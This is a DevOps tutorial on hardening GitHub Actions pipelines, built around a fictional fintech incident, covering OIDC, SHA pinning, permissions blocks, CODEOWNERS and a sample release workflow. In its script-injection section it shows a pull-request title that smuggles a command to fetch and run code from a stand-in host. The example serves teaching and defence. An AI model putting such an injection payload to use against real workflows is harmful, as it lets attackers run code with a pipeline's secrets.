# Secure Pipelines

*CI/CD › Security*

Source: https://algorithmxlr8.io/devops/engineering/home/topic/ci-cd-secure-pipelines

Kiara was the only platform engineer at a lending fintech in Pune, looking after 23 repositories on GitHub Actions. Every deploy workflow used the same two repository secrets, an AWS access key and its secret key, created three years earlier for a user called `ci-deployer`. That user had AdministratorAccess because, as the original author wrote in a commit message, "it was quicker".

One Saturday at 6:40 AM, an AWS billing alert woke Kiara up. Someone had launched 48 GPU instances in a region the company never used, and the forecast bill had crossed ₹4.6 lakh. The trail led back to a small third party action the team used to list changed files. It was referenced by a version tag, the tag had been moved to a malicious commit, and that commit printed every secret on the runner into the build log. One of their repositories was public, so the keys sat in a public log for almost four hours.

Kiara revoked the key, killed the instances and spent the weekend writing an incident report. On Monday the CTO asked a simple question: "How do we make sure the pipeline itself can never do this again?" This lesson is the answer Kiara built.

![Map of this topic. A black header node reads Secure Pipelines and points to six parts. Attack paths, how pipelines get hit. Pinned actions, SHA not tags. Least privilege, the permissions block. Protected workflows, CODEOWNERS and approvals. OIDC not keys, no stored secrets. Scan and sign, plus interview questions.](../images/ci-cd-secure-pipelines/1796023165101-338073936.png)

*A quick map of what this topic covers. Each part gets its own section below.*

---

## 1. What a Secure Pipeline Actually Is

> 💡 **In one line**
> 
> A secure pipeline is a CI/CD setup where the pipeline itself is treated as production infrastructure: it runs with the least access it needs, holds no long lived secrets, uses only pinned and reviewed code, and leaves a verifiable record of what it built and deployed.

Earlier topics in this module covered secret management, dependency scanning and image scanning. Those protect the *code passing through* the pipeline. This topic is about the pipeline *as a target*. A CI runner can read your source, holds deploy credentials and pushes straight to production. For an attacker, that is the most valuable machine in the company.

The big shift in thinking is simple. Stop asking "is my app secure?" and also ask "if someone controls one step of my pipeline for ten minutes, what can they reach?" A secure pipeline makes that answer as small as possible.

---

## 2. How Pipelines Get Attacked

Real incidents follow a handful of patterns. Knowing them tells you exactly which controls matter.

| Attack | How it happens | Control that stops it |
|---|---|---|
| Compromised third party action | A tag like @v2 is moved to malicious code, as happened to tj-actions/changed-files in March 2025 | Pin actions to a full commit SHA |
| Stolen long lived keys | Static cloud keys in secrets leak through logs or a bad step | OIDC with short lived credentials |
| Poisoned pipeline execution | A pull request edits the workflow file or a build script to run attacker code | CODEOWNERS on workflow files, no secrets for fork PRs |
| Script injection | A PR title or branch name is pasted into a shell command | Pass untrusted values through env variables |
| Over powered token | GITHUB_TOKEN can push code or create releases when it only needed to read | An explicit permissions block per job |
| Persistent runner | A self hosted runner keeps files and processes between jobs | Ephemeral runners, one job per machine |

Kiara's incident combined two rows: a moved tag and a static admin key. Either control alone would have shrunk the damage to almost nothing.

---

## 3. Least Privilege for the Pipeline Token

Every GitHub Actions job gets an automatic `GITHUB_TOKEN`. Organisations created in recent years default it to read only, but older organisations and repositories may still grant read and write on almost everything. Never rely on the default. Set it in the workflow.

```yaml
permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      id-token: write
      attestations: write
```

*A top level read only default, then each job asks only for what it needs.*

- **contents: read:** lets the job check out code but not push commits or tags.
- **id-token: write:** lets the job request an OIDC token for cloud login. It does not grant write access to the repository.
- **attestations: write:** lets the job store a signed build provenance record.
- **Anything not listed:** is set to none once you declare a permissions block, so a forgotten scope fails safe.

Also set `persist-credentials: false` on `actions/checkout`. Otherwise the token stays in the local git config for later steps, where any compromised tool can read it.

---

## 4. Replace Stored Keys With OIDC

The root cause of Kiara's bill was a key that never expired. With OpenID Connect, the pipeline holds no cloud secret at all. GitHub signs a short lived identity token for the job, and AWS swaps it for temporary credentials only if the token matches a trust policy you wrote.

![OIDC login flow from top to bottom. The deploy job starts with id-token write permission. The GitHub OIDC provider signs a short lived token. AWS STS receives it through AssumeRoleWithWebIdentity, highlighted in yellow. The trust policy check compares repo, environment and audience, also yellow. Finally temporary credentials are issued that expire in about one hour, shown in black.](../images/ci-cd-secure-pipelines/1796023165809-927872558.png)

*Nothing secret is stored in GitHub. The token proves who is asking, and AWS decides what they get.*

The IAM role's trust policy is where the real security lives. This one only trusts jobs from one repository that run in the `production` environment.

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:example-fin/loan-web:environment:production"
        }
      }
    }
  ]
}
```

*Trust policy for the gha-web-deploy role. Without the sub condition, any repository on GitHub could assume it.*

In the job, the `aws-actions/configure-aws-credentials` action needs only the role ARN and region. Running `aws sts get-caller-identity` right after it proves the login worked. In the job log the output looks like this; the IDs are examples.

```plaintext
{
    "UserId": "AROAZ4EXAMPLE7KQ2XYZ:GitHubActions",
    "Account": "123456789012",
    "Arn": "arn:aws:sts::123456789012:assumed-role/gha-web-deploy/GitHubActions"
}
```

Notice `assumed-role` in the ARN. That is a temporary session, not an IAM user, and it dies on its own. Azure and Google Cloud support the same pattern through workload identity federation, so this is not an AWS only trick.

---

## 5. Pin Third Party Actions to a Commit SHA

A tag like `v7` is just a movable pointer. Whoever controls the repository can point it at new code tomorrow. A full 40 character commit SHA cannot be changed, so pinning to it means you run exactly the code you reviewed.

```bash
git ls-remote https://github.com/actions/checkout refs/tags/v7.0.1
```

*Look up the commit a tag points to today, read that code, then pin to the SHA.*

```plaintext
3d3c42e5aac5ba805825da76410c181273ba90b1	refs/tags/v7.0.1
```

These are the pins used in the workflow later in this lesson, looked up the same way in November 2026.

| Action | Tag | Pinned commit |
|---|---|---|
| actions/checkout | v7.0.1 | 3d3c42e5aac5ba805825da76410c181273ba90b1 |
| actions/setup-node | v7.1.0 | 949feb2413d6458794dcd2491c4babbbce0c15c1 |
| actions/attest-build-provenance | v4.2.2 | 4d101475d8b20a2381f78447822ac1eab6504dd8 |
| actions/upload-artifact | v7.0.2 | cf430e030ddbb5b0abf93d22962f4752f3646cd9 |
| actions/download-artifact | v8.0.2 | 9000827ccba6bdab643e8b6fd33ac0654aef8333 |
| aws-actions/configure-aws-credentials | v6.3.1 | 45666896f5d8e0f10ae255413f3a4cdd03bdc8f5 |

Pinning does not mean freezing forever. Dependabot understands SHA pins and opens pull requests to bump them, so updates still arrive, but each one is a reviewed change instead of a silent one. GitHub also lets organisation admins enforce SHA pinning and allow only listed actions under the repository and organisation Actions settings.

---

## 6. Untrusted Input and Pull Requests From Forks

Anything an outsider can type ends up in the `github` context: PR titles, branch names, issue comments. If you paste it straight into a `run` script, the expression is expanded *before* bash sees it. A PR titled `fix"; curl evil.sh | bash; echo "` becomes a command.

```yaml
- run: echo "Checking PR ${{ github.event.pull_request.title }}"
```

*Vulnerable: the title is pasted into the script text.*

actionlint catches this. Running it on that workflow prints the following.

```plaintext
.github/workflows/pr-check.yml:13:36: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
```

```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking PR $PR_TITLE"
```

*Safe: the value arrives as data in a variable, never as script text.*

Fork pull requests need the same care. The `pull_request` trigger runs fork code with a read only token and no secrets, which is safe. The `pull_request_target` trigger runs with your secrets and a write token, because it is meant for labelling and commenting. Checking out and building the fork's code inside `pull_request_target` hands your secrets to a stranger.

---

## 7. Protect the Pipeline Definition Itself

If anyone with write access can edit `.github/workflows`, every other control is one commit away from being deleted. Kiara added a CODEOWNERS file so the platform team must approve any pipeline change.

```plaintext
/.github/workflows/ @example-fin/platform-team
/.github/CODEOWNERS @example-fin/platform-team
/scripts/deploy/ @example-fin/platform-team
```

*CODEOWNERS only works when the branch ruleset requires code owner review.*

1. **Create a branch ruleset** for `main`: require a pull request, one approval, code owner review and passing status checks.
2. **Block force pushes and deletions** on `main` so history cannot be rewritten after a deploy.
3. **Create a production environment** under repository settings with required reviewers and a deployment branch rule that allows only `main`.
4. **Point the OIDC trust policy** at that environment, so even a workflow on another branch cannot get production credentials.
5. **Use ephemeral runners:** GitHub hosted runners give each job a fresh VM. For self hosted runners, register with `--ephemeral` or use Actions Runner Controller, and never attach them to public repositories.

---

## 8. Putting It Together: Kiara's Release Workflow

![Secure release pipeline in two rows. Top row from left to right: a reviewed change with a CODEOWNERS check, then an ephemeral runner with a fresh VM per job, then scans and tests with gitleaks and npm audit in yellow. That leads to the bottom row: an attestation, a signed build record in yellow, then an approval gate on the production environment, then the final black step, an OIDC deploy with no stored keys.](../images/ci-cd-secure-pipelines/1796023166520-546671294.png)

*Every stage removes one thing an attacker could abuse.*

```yaml
name: release

on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      id-token: write
      attestations: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: Scan history for secrets
        run: docker run --rm -v "$PWD:/repo" ghcr.io/gitleaks/gitleaks:v8.30.1 git /repo --redact
      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1
        with:
          node-version: 24
          cache: npm
      - run: npm ci --ignore-scripts
      - run: npm audit --omit=dev --audit-level=high
      - run: npm test
      - run: npm run build
      - uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8
        with:
          subject-path: dist/**
      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9
        with:
          name: web-dist
          path: dist/

  deploy:
    needs: build
    runs-on: ubuntu-24.04
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333
        with:
          name: web-dist
          path: dist/
      - uses: aws-actions/configure-aws-credentials@45666896f5d8e0f10ae255413f3a4cdd03bdc8f5
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-web-deploy
          aws-region: ap-south-1
      - run: aws sts get-caller-identity
      - run: aws s3 sync dist/ s3://example-fin-web-prod/ --delete
```

*.github/workflows/release.yml, checked with actionlint and yamllint.*

- **fetch-depth: 0:** gives gitleaks the full history, because secrets are often committed and "deleted" later.
- **npm ci --ignore-scripts:** installs exact versions from the lockfile without running package install scripts, a common malware path.
- **npm audit --audit-level=high:** fails the build only for high and critical issues in production dependencies.
- **attest-build-provenance:** records which repository, commit and workflow produced the files, signed through Sigstore. Anyone can later check it with `gh attestation verify`.
- **environment: production:** pauses the deploy job until a required reviewer approves, and is the value the trust policy checks.

When gitleaks finds a secret, the step fails and the log shows a short summary like this. The timestamps and sizes will differ.

```plaintext
4:12AM INF 1286 commits scanned.
4:12AM INF scanned ~48213760 bytes (48.21 MB) in 6.4s
4:12AM WRN leaks found: 2
Error: Process completed with exit code 1.
```

> 💡 **Why layers matter**
> 
> No single control is perfect. A pinned action can still have a bug, and a reviewer can miss something. But an attacker now needs a reviewed malicious change, on main, approved for production, before getting credentials that expire in an hour. Each layer turns an easy attack into a hard one.

---

## 9. Myths and Mistakes

**✅ Pros**

- Reality: the pipeline holds the keys to production, so it needs the same care as production.
- Reality: private repositories still run third party code you did not write.
- Reality: masking hides known secret values but cannot stop a step from sending them elsewhere.
- Reality: OIDC setup takes about an hour and removes a whole class of leaks.

**❌ Cons**

- Myth: CI is just a build tool, so security work belongs to the app.
- Myth: our repo is private, so pinning actions does not matter.
- Myth: GitHub masks secrets in logs, so leaks cannot happen.
- Myth: OIDC is too complex for a small team.

#### Mistakes beginners make

| Mistake | What goes wrong | Do this instead |
|---|---|---|
| One admin key shared by all repos | One leak opens the whole AWS account | One OIDC role per repo with only the needed policy |
| Trust policy without a sub condition | Any GitHub repository can assume the role | Match repo and environment in the sub claim |
| Using @main or @v2 for actions | Code changes under you without review | Pin to a full commit SHA and let Dependabot bump it |
| Building fork code in pull_request_target | Strangers run code with your secrets | Use pull_request for builds from forks |
| No review on workflow file changes | Controls can be removed in one commit | CODEOWNERS plus a ruleset requiring code owner review |

---

## 10. Interview Questions on This Topic

| Question | What a strong answer includes |
|---|---|
| How do you secure a CI/CD pipeline? | Least privilege token, OIDC, pinned actions, protected workflow files, scans, provenance, approvals |
| Why pin actions to a SHA? | Tags are mutable; SHAs are not; mention a real compromise like tj-actions |
| How does OIDC from GitHub to AWS work? | Signed JWT, AssumeRoleWithWebIdentity, trust policy on aud and sub, temporary credentials |
| pull_request vs pull_request_target? | Secrets and token scope, and why fork code must not run in the second |
| What is script injection in workflows? | Expressions expand before the shell runs; pass untrusted values through env |

#### A weak answer and a strong one

> We keep our AWS keys in GitHub secrets, so they are encrypted and safe.

> Secrets are encrypted at rest, but any step that runs can read them, so a compromised action can leak them. We moved to OIDC: the job gets a short lived token, AWS checks repo and environment in the trust policy, and credentials expire in an hour. We also pin every action to a SHA and require platform team review on workflow files.

The strong answer shows the candidate understands *where* the risk is, not only which feature to turn on.

---

## 11. Try This Today

All of this works on a free GitHub account and the AWS free tier. Give it about 45 minutes.

- **Audit:** install actionlint (`brew install actionlint` or download a release) and run `actionlint` in one of your repos. Fix every expression warning.
- **Lock the token:** add `permissions: contents: read` at the top of each workflow and see which jobs break. Grant only what they need.
- **Pin:** replace one tag with a SHA using `git ls-remote`, then enable Dependabot for `github-actions`.
- **OIDC:** add the GitHub OIDC provider in IAM, create a role with the trust policy above for your repo, and run `aws sts get-caller-identity` from a workflow.

Three months after the incident, news broke of another popular action being compromised. Kiara checked the pins in five minutes: every repository was on a reviewed SHA, and even a bad step would have found no cloud keys to steal. The bill that month was back to its usual ₹38,000.

---

## 12. Key Takeaways

- Treat the pipeline as production: it can read code, hold credentials and deploy.
- Set an explicit permissions block and give each job only the scopes it needs.
- Use OIDC with a tight trust policy instead of long lived cloud keys.
- Pin third party actions to full commit SHAs and update them through reviewed pull requests.
- Guard workflow files with CODEOWNERS, rulesets and production environment approvals.
- Next up is **Build Logs**, which shows how to read, search and keep pipeline logs so a failing build tells you what went wrong in minutes.
